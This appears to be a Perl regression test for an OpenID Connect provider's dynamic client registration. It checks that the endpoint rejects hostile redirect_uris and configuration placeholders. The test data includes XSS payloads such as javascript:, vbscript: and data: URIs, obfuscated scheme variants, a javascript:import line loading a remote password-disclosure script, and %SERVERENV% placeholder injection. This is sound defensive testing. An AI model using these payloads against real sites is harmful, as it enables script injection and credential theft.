use warnings;
use Test::More;
use strict;
use IO::String;
use LWP::UserAgent;
use LWP::Protocol::PSGI;
use MIME::Base64;
use JSON;

BEGIN {
    require 't/test-lib.pm';
    require 't/oidc-lib.pm';
}

my $res;

# Initialization
ok( my $op = op(), 'OP portal' );

my $register_data = {
    "application_type" => "web",
    "redirect_uris"    => [
        'javascript:confirm(document.domain)',
        'javascript:import("https://xss.lhq.at/password-disclosure.js")'
    ],
    "client_name"                => "My Example",
    "logo_uri"                   => "https://client.example.org/logo.png",
    "subject_type"               => "pairwise",
    "token_endpoint_auth_method" => "client_secret_basic",
};

my $register_data_json = JSON::to_json($register_data);

ok(
    $res = $op->_post(
        "/oauth2/register",
        IO::String->new($register_data_json),
        accept => 'application/json',
        length => length($register_data_json),
    ),
    "Post register data with bad redirect_uris"
);

ok( $res->[0] == 400, "Return code is 400" ) or explain( $res->[0], 400 );

# Browsers ignore the case of the scheme, ASCII tab and newline and leading
# control characters (#4004)
foreach my $bad (
    'JavaScript:alert(1)',
    'VBScript:msgbox(1)',
    'DATA:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
    "java\tscript:alert(1)",
    "java\nscript:alert(1)",
    "\x01 javascript:alert(1)",
  )
{
    my $json = JSON::to_json( { %$register_data, redirect_uris => [$bad] } );
    ok(
        $res = $op->_post(
            "/oauth2/register",
            IO::String->new($json),
            accept => 'application/json',
            length => length($json),
        ),
        "Post register data with redirect_uris " . JSON::to_json( [$bad] )
    );
    ok( $res->[0] == 400, "Return code is 400" ) or explain( $res->[0], 400 );
}

# redirect_uris entries that are not non-empty strings (#3826)
foreach my $bad ( [ [] ], [ {} ], [undef], [''], ['  '] ) {
    my $json = JSON::to_json( { %$register_data, redirect_uris => $bad } );
    ok(
        $res = $op->_post(
            "/oauth2/register",
            IO::String->new($json),
            accept => 'application/json',
            length => length($json),
        ),
        "Post register data with redirect_uris " . JSON::to_json($bad)
    );
    ok( $res->[0] == 400, "Return code is 400" ) or explain( $res->[0], 400 );
    is( eval { JSON::from_json( $res->[2]->[0] )->{error} },
        'invalid_client_metadata', 'Error is invalid_client_metadata' );
}
ok( !-e "$main::tmpDir/lmConf-2.json", 'No RP has been registered' );

# Configuration placeholders must be refused: they would be expanded when the
# configuration is loaded, with or without useServerEnv (#3892)
$register_data->{redirect_uris} = ['http://rp.example.org/'];
foreach my $useServerEnv ( 0, 1 ) {
    &Lemonldap::NG::Handler::Main::cfgNum( 0, 0 );
    ok( $op = op($useServerEnv), "OP portal with useServerEnv=$useServerEnv" );
    foreach my $field (qw(redirect_uris jwks_uri logo_uri client_name)) {
        my $value = "https://rp.example.org/?%SERVERENV:PATH%";
        $value = [$value] if $field eq 'redirect_uris';
        my $json = JSON::to_json( { %$register_data, $field => $value } );
        ok(
            $res = $op->_post(
                "/oauth2/register",
                IO::String->new($json),
                accept => 'application/json',
                length => length($json),
            ),
            "Post register data with a placeholder in $field"
        );
        ok( $res->[0] == 400, "Return code is 400" )
          or explain( $res->[0], 400 );
        is( eval { JSON::from_json( $res->[2]->[0] )->{error} },
            'invalid_client_metadata', 'Error is invalid_client_metadata' );
    }
    ok( !-e "$main::tmpDir/lmConf-2.json", 'No RP has been registered' );
}

# Registration without placeholder still works
my $json = JSON::to_json($register_data);
ok(
    $res = $op->_post(
        "/oauth2/register",
        IO::String->new($json),
        accept => 'application/json',
        length => length($json),
    ),
    "Post valid register data"
);
ok( $res->[0] == 201, "Return code is 201" ) or explain( $res->[0], 201 );
ok( -e "$main::tmpDir/lmConf-2.json", 'RP has been registered' );

clean_sessions();
done_testing();

sub op {
    my ($useServerEnv) = @_;
    my %configStorage = %{ $LLNG::Manager::Test::defaultIni->{configStorage} };
    $configStorage{useServerEnv} = 1 if $useServerEnv;
    return LLNG::Manager::Test->new( {
            ini => {
                configStorage                   => \%configStorage,
                domain                          => 'idp.com',
                portal                          => 'http://auth.op.com/',
                authentication                  => 'Demo',
                userDB                          => 'Same',
                issuerDBOpenIDConnectActivation => 1,
                issuerDBOpenIDConnectRule       => '$uid eq "french"',
                oidcRPMetaDataExportedVars      => {
                    rp => {
                        email       => "mail",
                        family_name => "extract_sn",
                        name        => "cn"
                    }
                },
                oidcServiceDynamicRegistrationExportedVars =>
                  { "extra_var" => "mail" },
                oidcServiceDynamicRegistrationExtraClaims =>
                  { "extra_claim" => "extra_var" },
                oidcServiceAllowHybridFlow            => 1,
                oidcServiceAllowImplicitFlow          => 1,
                oidcServiceAllowDynamicRegistration   => 1,
                oidcServiceAllowAuthorizationCodeFlow => 1,
                oidcRPMetaDataMacros                  => {
                    rp => {
                        extract_sn => '(split(/\s/, $cn))[1]',
                    }
                },
                oidcRPMetaDataOptions => {
                    rp => {
                        oidcRPMetaDataOptionsDisplayName       => "RP",
                        oidcRPMetaDataOptionsIDTokenExpiration => 3600,
                        oidcRPMetaDataOptionsClientID          => "rpid",
                        oidcRPMetaDataOptionsIDTokenSignAlg    => "HS512",
                        oidcRPMetaDataOptionsBypassConsent     => 1,
                        oidcRPMetaDataOptionsClientSecret      => "rpsecret",
                        oidcRPMetaDataOptionsUserIDAttr        => "",
                        oidcRPMetaDataOptionsAccessTokenExpiration => 3600,
                    }
                },
                oidcOPMetaDataOptions           => {},
                oidcOPMetaDataJSON              => {},
                oidcOPMetaDataJWKS              => {},
                oidcServiceMetaDataAuthnContext => {
                    'loa-4' => 4,
                    'loa-1' => 1,
                    'loa-5' => 5,
                    'loa-2' => 2,
                    'loa-3' => 3
                },
                oidcServicePrivateKeySig => oidc_key_op_private_sig,
                oidcServicePublicKeySig  => oidc_cert_op_public_sig,
            }
        }
    );
}

